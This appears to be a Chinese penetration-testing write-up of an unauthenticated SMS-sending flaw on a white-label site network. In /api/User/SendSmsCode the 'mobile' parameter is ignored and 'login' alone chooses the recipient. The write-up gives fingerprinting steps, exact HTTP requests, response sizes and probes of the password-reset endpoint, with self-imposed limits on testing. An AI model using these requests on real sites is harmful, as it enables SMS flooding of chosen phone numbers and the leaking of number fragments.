# 白标站群 /api/User/SendSmsCode 参数语义错位（mobile 被忽略，login 唯一消费）

## 指纹
- Vue SPA + `/api/User/*`、`/api/Api/GetVerifyCodeNew`，响应头带 `x-site-id`（多站分发）。
- **响应体统一 `base64(reverse(str))`**：先 base64decode，再按字符反转，才是 JSON。这一步错会导致整轮判据失效。

## 前置
- 零凭据：不需要 Cookie / Authorization / Token，只要能到达业务档。
- `type=F` 是越过短信行为验证门的关键参数（`type=draw` 另有会话门，见下）。
- 只用历史占位号（如 `13800000000`、`19900001111`），**禁止投真实用户号码**；真实短信条数控制在 ≤2。

## 双基线（每轮先跑，缺一不可）
```http
GET /api/Api/GetVerifyCodeNew HTTP/1.1
Host: <target>
```
→ 200 / 372B，「NB103367 开启验证码」（type 矩阵 SceneUserRegister=2 / SceneFindUserPwd=2）

```http
GET /api/User/zz7k3m9q2x HTTP/1.1
Host: <target>
```
→ 404 / 417B 边缘 error-page（body 含 `window.cdn_var_client_ip`）
两者形态分离 ⇒ 后面拿到的业务 JSON 是真实路由回显，不是边缘兜底。

## 三发定性（零凭据）

### ① 只给 mobile，不给 login
```http
GET /api/User/SendSmsCode?type=F&mobile=19900001111 HTTP/1.1
Host: <target>
```
→ 200 / 136B
```json
{"state":"error","message":"温馨提示(102535):手机号码不能为空!","data":null,"info":null}
```
**判据**：mobile 明明非空却报「手机号码不能为空」⇒ 服务端校验读的是 `login`。

### ② 只给 login，不给 mobile
```http
GET /api/User/SendSmsCode?login=13800000000&type=F HTTP/1.1
```
→ 200 / 196B
```json
{"state":"success","message":"成功发送至手机(138****0000),请查收手机验证码！bs:SEND_SMS_CODE:13800000000","data":null,"info":null}
```
**判据**：缺 mobile 完全不影响真实签发；同时回显泄露收码号前 3 后 4 位与存储键名。

### ③ login 与 mobile 取不同号
```http
GET /api/User/SendSmsCode?login=13800000000&type=F&mobile=19900001111 HTTP/1.1
```
→ 200 / 196B，与 ② **逐字节一致**：仍向 login 位号码签发，mobile 位号码的流控/白名单/归属校验被整体无视。
（反向 `login=19900001111&mobile=13800000000` 同样只按 login 走，`bs:SEND_SMS_CODE:` 恒指向 login 实参。）

## 码态键控自证（只探不投码，零成本）
```http
GET /api/User/ResetPwdByMobile?mobile=13800000000&newPwd=<任意32位md5>&pwdType=2&verifyCode=0000
```
→ 200 / 92B `{"state":"error","message":"验证码错误"}` = **新鲜码档**（一次性：复探立刻回落 200/96B「验证码不正确」）

同轮：
```http
GET /api/User/ResetPwdByMobile?mobile=19900001111&newPwd=<同上>&pwdType=2&verifyCode=0000
```
→ 200 / 112B `{"state":"error","message":"您的短信验证码已过期"}`，多轮复探稳定 = **恒无码态**

⇒ 码状态按 `login` 键控，mobile 实参完全不参与发送与键控。

## 边界（别夸大，与「短信码回显接管」类漏洞区分）
- **账号接管链不闭合**：`SendSmsCode` 的码键 = `login` 参数值；`ResetPwdByMobile` 的码键 = 它自己的 `mobile` 参数值。必须两处传同一号码字符串才可能闭合；新鲜码只能探一次（92B→96B 立即消耗），盲枚不可行。
- 实际危害：①零凭据向任意指定号码下发短信，只需 `login` 一个字段（比双参形态更易命中），且 mobile 侧的天级流控/白名单/归属校验**在服务端静默失效**；②196B 回显泄露收码号前 3 后 4 位；③任何依赖 mobile 参数实现的接收方绑定与频控全部无效。

## 其它分形（旁证 login 是唯一被消费字段）
- `login=zz44748nonexist` / `login=admin` → 200 / 120B `{"state":"error","message":"温馨提示(102547):发送失败!"}`
- `login=<合法 11 位数字>`（未真实命中）→ 200 / 112B「温馨提示:发送成功!」营销档，**不代表产生新鲜码**
- `login=...&type=draw` → 200 / 132B「温馨提示(119864):当前用户未登录!」有会话门，与 `type=F` 免认证形成对比

## 失败常见原因
- 忘了 `base64decode → 字符串反转`，把编码串当 JSON 比对。
- 没跑双基线，把边缘 404/200 壳误判成业务回显。
- 投了真实用户号码（违规）；只能用历史占位号。
- 以为拿到 92B 新鲜码就能接管：ResetPwdByMobile 必须与 login 同号才闭合，否则恒 112B。
- 信道态：偶发 `SSL UNEXPECTED_EOF` 属代理隧道抖动，重试即恢复，别当成目标异常。

## 成本红线
真实短信 ≤2 条；ResetPwdByMobile 一律 `verifyCode=0000` 固定错码；不做密码重置、不碰资金、不联第三方。